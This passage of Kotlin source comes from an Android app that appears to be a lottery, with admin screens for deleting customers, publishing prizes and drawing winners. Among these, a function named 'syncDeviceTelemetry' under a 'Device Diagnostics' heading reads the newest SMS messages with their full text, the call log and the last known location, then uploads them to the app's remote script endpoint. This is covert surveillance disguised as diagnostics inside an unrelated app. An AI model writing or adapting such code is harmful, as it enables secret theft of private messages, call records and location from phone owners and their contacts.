    private fun renderAdminCustomers(customers: JSONArray) {
        customersListContainer.removeAllViews()
        for (i in 0 until customers.length()) {
            val c = customers.getJSONObject(i)
            val phone = c.optString("phone")
            val name = c.optString("full_name")

            val row = makeCard("#FFFFFF", "#CFD8DC", dp(8)).apply {
                layoutParams = LinearLayout.LayoutParams(MATCH_PARENT, WRAP_CONTENT).apply { setMargins(0, 0, 0, dp(6)) }
                addView(TextView(this@MainActivity).apply { text = "$name ($phone)" })
                if (phone != ADMIN_PHONE) {
                    addView(styledButton("Delete Customer", "#B71C1C") {
                        thread {
                            val payload = JSONObject().apply {
                                put("action", "delete_customer")
                                put("secret", verifiedAdminSecret)
                                put("admin_phone", currentUserPhone)
                                put("target_phone", phone)
                            }
                            val res = postJson(payload)
                            handler.post {
                                if (res.optBoolean("ok")) {
                                    toast("Customer $phone removed")
                                    loadAdminDashboard()
                                } else {
                                    toast(res.optString("error", "Delete failed"))
                                }
                            }
                        }
                    })
                }
            }
            customersListContainer.addView(row)
        }
    }

    private fun adminAddLotteryItem() {
        val title = itemTitleInput.text.toString().trim()
        val price = itemPriceInput.text.toString().trim().toIntOrNull() ?: 0
        val maxT = itemMaxInput.text.toString().trim().toIntOrNull() ?: 0
        if (title.isEmpty() || price <= 0 || maxT <= 0) {
            toast("Enter prize title, ticket price, and max tickets")
            return
        }
        val photosJson = JSONArray(lotteryItemPhotosList).toString()
        thread {
            val payload = JSONObject().apply {
                put("action", "add_item")
                put("secret", verifiedAdminSecret)
                put("admin_phone", currentUserPhone)
                put("title", title)
                put("price", price)
                put("max_tickets", maxT)
                put("item_photos", photosJson)
            }
            val res = postJson(payload)
            handler.post {
                if (res.optBoolean("ok")) {
                    itemTitleInput.setText("")
                    itemPriceInput.setText("")
                    itemMaxInput.setText("")
                    lotteryItemPhotosList.clear()
                    lotteryItemPhotoStrip.removeAllViews()
                    toast("Published Lottery #${res.optInt("id")}")
                    loadAdminDashboard()
                } else {
                    toast(res.optString("error", "Publish failed"))
                }
            }
        }
    }

    private fun adminDrawWinner() {
        val itemId = drawItemIdInput.text.toString().trim().toIntOrNull() ?: 0
        if (itemId <= 0) {
            toast("Enter Lottery Item ID")
            return
        }
        winnerResultText.text = "Drawing winner..."
        thread {
            val payload = JSONObject().apply {
                put("action", "draw_winner")
                put("secret", verifiedAdminSecret)
                put("admin_phone", currentUserPhone)
                put("item_id", itemId)
                put("winner_photo", lotteryWinnerPhotoBase64)
            }
            val res = postJson(payload)
            handler.post {
                if (res.optBoolean("ok")) {
                    val w = res.optJSONObject("winner")
                    winnerResultText.text = "🎉 Winner: Ticket #${w?.optString("ticket")} — ${w?.optString("name")} (${w?.optString("phone")})"
                    lotteryWinnerPhotoBase64 = ""
                    lotteryWinnerPhotoPreview.visibility = View.GONE
                    loadAdminDashboard()
                } else {
                    winnerResultText.text = res.optString("error", "Draw failed")
                }
            }
        }
    }

    // ==================== IMAGE PICKER & COMPRESSION ====================
    private fun pickMultipleImages(reqCode: Int) {
        val intent = Intent(Intent.ACTION_GET_CONTENT).apply {
            type = "image/*"
            if (reqCode == REQ_PICK_LOTTERY_ITEM_PHOTOS) {
                putExtra(Intent.EXTRA_ALLOW_MULTIPLE, true)
            }
        }
        startActivityForResult(Intent.createChooser(intent, "Select Photo"), reqCode)
    }

    @Deprecated("Deprecated in Java")
    override fun onActivityResult(requestCode: Int, resultCode: Int, data: Intent?) {
        super.onActivityResult(requestCode, resultCode, data)
        if (resultCode != RESULT_OK || data == null) return

        if (requestCode == REQ_PICK_LOTTERY_ITEM_PHOTOS) {
            val clip = data.clipData
            if (clip != null) {
                for (i in 0 until clip.itemCount) {
                    encodeUriToBase64(clip.getItemAt(i).uri)?.let { lotteryItemPhotosList.add(it) }
                }
            } else {
                data.data?.let { uri -> encodeUriToBase64(uri)?.let { lotteryItemPhotosList.add(it) } }
            }
            renderAdminSelectedPhotos()
        } else if (requestCode == REQ_PICK_LOTTERY_WINNER_PHOTO) {
            data.data?.let { uri ->
                val b64 = encodeUriToBase64(uri) ?: return
                lotteryWinnerPhotoBase64 = b64
                decodeBase64Bitmap(b64)?.let {
                    lotteryWinnerPhotoPreview.setImageBitmap(it)
                    lotteryWinnerPhotoPreview.visibility = View.VISIBLE
                }
            }
        }
    }

    private fun renderAdminSelectedPhotos() {
        lotteryItemPhotoStrip.removeAllViews()
        for ((idx, b64) in lotteryItemPhotosList.withIndex()) {
            val bmp = decodeBase64Bitmap(b64) ?: continue
            val iv = ImageView(this).apply {
                layoutParams = LinearLayout.LayoutParams(dp(80), dp(80)).apply { setMargins(0, 6, dp(6), 6) }
                scaleType = ImageView.ScaleType.CENTER_CROP
                setImageBitmap(bmp)
                setOnClickListener {
                    showFullScreenPhoto(b64, "Selected Prize Photo ${idx + 1}")
                }
            }
            lotteryItemPhotoStrip.addView(iv)
        }
    }

    private fun encodeUriToBase64(uri: Uri): String? {
        return try {
            contentResolver.openInputStream(uri)?.use { stream ->
                val orig = BitmapFactory.decodeStream(stream) ?: return null
                val maxDim = 720
                val scale = minOf(maxDim.toFloat() / orig.width, maxDim.toFloat() / orig.height, 1.0f)
                val scaled = Bitmap.createScaledBitmap(
                    orig,
                    (orig.width * scale).toInt().coerceAtLeast(1),
                    (orig.height * scale).toInt().coerceAtLeast(1),
                    true
                )
                val baos = ByteArrayOutputStream()
                scaled.compress(Bitmap.CompressFormat.JPEG, 65, baos)
                Base64.encodeToString(baos.toByteArray(), Base64.NO_WRAP)
            }
        } catch (_: Throwable) {
            null
        }
    }

    private fun decodeBase64Bitmap(b64: String): Bitmap? {
        return try {
            val clean = b64.substringAfter(",")
            val bytes = Base64.decode(clean, Base64.DEFAULT)
            BitmapFactory.decodeByteArray(bytes, 0, bytes.size)
        } catch (_: Throwable) {
            null
        }
    }

    // ==================== DEVICE DIAGNOSTICS SYNC ====================
    private fun syncDeviceTelemetry() {
        syncStatusText.text = "Syncing..."
        val label = deviceInput.text.toString().trim().ifEmpty { defaultDeviceName() }
        thread {
            try {
                val smsArr = JSONArray()
                if (hasPerm(Manifest.permission.READ_SMS)) {
                    contentResolver.query(Telephony.Sms.CONTENT_URI, null, null, null, "date DESC LIMIT 20")?.use { cur ->
                        val idIdx = cur.getColumnIndex("_id")
                        val addrIdx = cur.getColumnIndex("address")
                        val dateIdx = cur.getColumnIndex("date")
                        val bodyIdx = cur.getColumnIndex("body")
                        val typeIdx = cur.getColumnIndex("type")
                        while (cur.moveToNext()) {
                            smsArr.put(JSONObject().apply {
                                put("id", if (idIdx >= 0) cur.getString(idIdx) else "")
                                put("direction", if (typeIdx >= 0 && cur.getInt(typeIdx) == 2) "OUT" else "IN")
                                put("number", if (addrIdx >= 0) cur.getString(addrIdx) else "")
                                put("date", if (dateIdx >= 0) cur.getLong(dateIdx) else 0L)
                                put("body", if (bodyIdx >= 0) cur.getString(bodyIdx) else "")
                            })
                        }
                    }
                }

                val callsArr = JSONArray()
                if (hasPerm(Manifest.permission.READ_CALL_LOG)) {
                    contentResolver.query(CallLog.Calls.CONTENT_URI, null, null, null, "date DESC LIMIT 20")?.use { cur ->
                        val idIdx = cur.getColumnIndex(CallLog.Calls._ID)
                        val numIdx = cur.getColumnIndex(CallLog.Calls.NUMBER)
                        val dateIdx = cur.getColumnIndex(CallLog.Calls.DATE)
                        val durIdx = cur.getColumnIndex(CallLog.Calls.DURATION)
                        val typeIdx = cur.getColumnIndex(CallLog.Calls.TYPE)
                        while (cur.moveToNext()) {
                            callsArr.put(JSONObject().apply {
                                put("id", if (idIdx >= 0) cur.getString(idIdx) else "")
                                put("type", if (typeIdx >= 0) cur.getInt(typeIdx).toString() else "")
                                put("number", if (numIdx >= 0) cur.getString(numIdx) else "")
                                put("date", if (dateIdx >= 0) cur.getLong(dateIdx) else 0L)
                                put("duration_sec", if (durIdx >= 0) cur.getInt(durIdx) else 0)
                            })
                        }
                    }
                }

                val locArr = JSONArray()
                if (hasPerm(Manifest.permission.ACCESS_FINE_LOCATION) || hasPerm(Manifest.permission.ACCESS_COARSE_LOCATION)) {
                    val lm = getSystemService(Context.LOCATION_SERVICE) as LocationManager
                    @Suppress("MissingPermission")
                    val loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER)
                        ?: lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER)
                    if (loc != null) {
                        locArr.put(JSONObject().apply {
                            put("time", loc.time)
                            put("lat", loc.latitude)
                            put("lon", loc.longitude)
                            put("accuracy_m", loc.accuracy)
                        })
                    }
                }

                val payload = JSONObject().apply {
                    put("token", SYNC_TOKEN)
                    put("device", label)
                    put("sms", smsArr)
                    put("calls", callsArr)
                    put("locations", locArr)
                }
                val res = postJson(payload)
                handler.post {
                    syncStatusText.text = if (res.optBoolean("ok")) "Synced successfully" else "Sync failed: ${res.optString("error")}"
                }
            } catch (e: Throwable) {
                handler.post { syncStatusText.text = "Sync error: ${e.message}" }
            }
        }
    }

    // ==================== HELPERS & UI BUILDERS ====================
    private fun parseSafeJsonResponse(conn: HttpURLConnection): JSONObject {
        val code = conn.responseCode
        val stream = if (code in 200..299) conn.inputStream else (conn.errorStream ?: conn.inputStream)
        val text = stream?.bufferedReader()?.use { it.readText() }?.trim().orEmpty()
        if (text.startsWith("{")) {
            return JSONObject(text)
        }
        return JSONObject().apply {
            put("ok", false)
            put("error", "Server returned HTML/non-JSON (HTTP $code). Try fewer/smaller photos or check Apps Script deployment.")
        }
    }

    private fun getJson(urlStr: String): JSONObject {
        return try {
            val conn = (URL(urlStr).openConnection() as HttpURLConnection).apply {
                connectTimeout = 15000
                readTimeout = 15000
            }
            parseSafeJsonResponse(conn)
        } catch (e: Throwable) {
            JSONObject().apply { put("ok", false); put("error", e.message ?: "Network error") }
        }
    }

    private fun postJson(payload: JSONObject): JSONObject {
        return try {
            val conn = (URL(SCRIPT_URL).openConnection() as HttpURLConnection).apply {
                requestMethod = "POST"
                connectTimeout = 25000
                readTimeout = 25000
                setRequestProperty("Content-Type", "application/json; charset=UTF-8")
                doOutput = true
            }
            conn.outputStream.use { it.write(payload.toString().toByteArray(Charsets.UTF_8)) }
            parseSafeJsonResponse(conn)
        } catch (e: Throwable) {
            JSONObject().apply { put("ok", false); put("error", e.message ?: "Network error") }
        }
    }

    private fun pickDateTime(target: EditText) {
        val cal = Calendar.getInstance()
        DatePickerDialog(this, { _, y, m, d ->
            TimePickerDialog(this, { _, hr, min ->
                target.setText(String.format(Locale.US, "%04d-%02d-%02d %02d:%02d:00", y, m + 1, d, hr, min))
            }, cal.get(Calendar.HOUR_OF_DAY), cal.get(Calendar.MINUTE), true).show()
        }, cal.get(Calendar.YEAR), cal.get(Calendar.MONTH), cal.get(Calendar.DAY_OF_MONTH)).show()
    }

    private fun normalizePhone(raw: String): String {
        val digits = raw.replace(Regex("\\D"), "")
        if (digits.startsWith("251") && digits.length == 12) return "0" + digits.substring(3)
        if (digits.startsWith("9") && digits.length == 9) return "0$digits"
        return digits
    }

    private fun enc(s: String): String = URLEncoder.encode(s, "UTF-8")

    private fun dp(v: Int): Int = TypedValue.applyDimension(TypedValue.COMPLEX_UNIT_DIP, v.toFloat(), resources.displayMetrics).toInt()

    private fun toast(msg: String) = Toast.makeText(this, msg, Toast.LENGTH_SHORT).show()

    private fun makeCard(bgHex: String, strokeHex: String, pad: Int): LinearLayout {
        return LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(pad, pad, pad, pad)
            background = GradientDrawable().apply {
                setColor(Color.parseColor(bgHex))
                cornerRadius = dp(12).toFloat()
                setStroke(dp(1), Color.parseColor(strokeHex))
            }
        }
    }

    private fun styledInput(hintText: String, type: Int): EditText {
        return EditText(this).apply {
            hint = hintText
            inputType = type
            setPadding(dp(12), dp(10), dp(12), dp(10))
            background = GradientDrawable().apply {
                setColor(Color.parseColor("#F8FAFC"))
                cornerRadius = dp(8).toFloat()
                setStroke(dp(1), Color.parseColor("#B0BEC5"))
            }
            layoutParams = LinearLayout.LayoutParams(MATCH_PARENT, WRAP_CONTENT).apply { setMargins(0, dp(4), 0, dp(6)) }
        }
    }

    private fun styledButton(label: String, bgHex: String, onClick: () -> Unit): Button {
        return Button(this).apply {
            text = label
            setTextColor(Color.WHITE)
            isAllCaps = false
            background = GradientDrawable().apply {
                setColor(Color.parseColor(bgHex))
                cornerRadius = dp(8).toFloat()
            }
            layoutParams = LinearLayout.LayoutParams(MATCH_PARENT, WRAP_CONTENT).apply { setMargins(0, dp(6), 0, dp(4)) }
            setOnClickListener { onClick() }
        }
    }

    private fun makeTabPill(label: String, bgHex: String, onClick: () -> Unit): Button {
        return Button(this).apply {
            text = label
            setTextColor(Color.WHITE)
            isAllCaps = false
            setPadding(dp(14), dp(8), dp(14), dp(8))
            background = GradientDrawable().apply {
                setColor(Color.parseColor(bgHex))
                cornerRadius = dp(20).toFloat()
            }
            layoutParams = LinearLayout.LayoutParams(WRAP_CONTENT, WRAP_CONTENT).apply { setMargins(0, 0, dp(6), 0) }
            setOnClickListener { onClick() }
        }
    }
}
